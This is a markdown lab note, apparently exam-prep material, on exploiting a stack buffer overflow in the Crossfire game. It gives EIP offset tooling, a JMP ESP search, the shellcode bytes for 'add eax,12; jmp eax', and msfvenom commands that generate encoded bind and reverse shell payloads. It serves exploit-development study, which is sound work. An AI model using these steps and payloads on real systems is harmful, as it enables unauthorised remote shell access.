## Goals
* EIP => JMP ESP => ESP containing payload
* **In Crossfire: EIP => JMP ESP => EAX + 12 bytes containing payload**

## Default bad characters
* 0x00 (Null)
* 0x0A (New Line '\n')
* 0x0D (Carriage Return '\r')
* 0x20 (ASCII Space)

## Tools
* Evans debugger: edb --run /usr/games/crossfire/bin/crossfire
* Click RUN twice to run
![image](https://user-images.githubusercontent.com/55306768/69902054-cf8a9780-13bb-11ea-9285-e3ee8ab32705.png)

## Crash the program with payloads
* Depends on program

## Control the EIP
* /usr/share/metasploit-framework/tools/exploit/pattern_create.rb -l 4379
* /usr/share/metasploit-framework/tools/exploit/pattern_offset.rb -l 4379 -q 46367046

## Finding JMP ESP
* Run the attacking payload
* EDB > Plugín > OpCodeSearcher > Opcode Search > ESP -> EIP
![image](https://user-images.githubusercontent.com/55306768/70059691-cbf14d80-1613-11ea-97e5-aa98652a22b7.png)

## Need to jump 12 characters in EAX (for crossfire application)
* /usr/share/metasploit-framework/tools/exploit/nasm_shell.rb
* nasm > add eax,12
* 00000000 83C00C add eax,byte +0xc
* nasm > jmp eax
* 00000000 FFE0 jmp eax

Hence need \x83\xc0\x0c\xff\xe0 in payload to jump 12 characters.

* We updated our script to JMP ESP.
![image](https://user-images.githubusercontent.com/55306768/70130569-5b9a0900-16b3-11ea-8c5c-8a22587dc6dd.png)

## Tracing if data in ESP is reached.
* Before running crossfire, put a breakpoint at JMP ESP address
![image](https://user-images.githubusercontent.com/55306768/70129312-1543aa80-16b1-11ea-9c66-78881ed259c1.png)

* EIP is pointing at x08134596 as expected. It is a JMP ESP.
![image](https://user-images.githubusercontent.com/55306768/70129531-808d7c80-16b1-11ea-92aa-ec36d29762ad.png)

* Press F8 Step over to execute JMP ESP (at EIP address).  The program will execute first stage shell code to jump to EAX + 12. 0xc is 12 in decimal.
![image](https://user-images.githubusercontent.com/55306768/70129998-525c6c80-16b2-11ea-8c22-ee28f54b71bf.png)

* Step over again to see EAX is now AAAAAAAAA…as expected. “Setup sound” is removed.
![image](https://user-images.githubusercontent.com/55306768/70130148-9d767f80-16b2-11ea-84ad-ce83e0c95552.png)

## To get a shell payload for x86 local Linux target and avoid bad characters.
* Shell bind tcp: `msfvenom -p linux/x86/shell_bind_tcp LPORT=4444 -f python -b "\x00\x0a\x0d\x20" -e x86/shikata_ga_nai`
* Reverse shell payload: `msfvenom -p linux/x86/shell_reverse_tcp LPORT=4444 -f python -b "\x00\x0a\x0d\x20" -e x86/shikata_ga_nai`

![image](https://user-images.githubusercontent.com/55306768/70221365-c6fade00-177a-11ea-9dc8-0a7500318826.png)




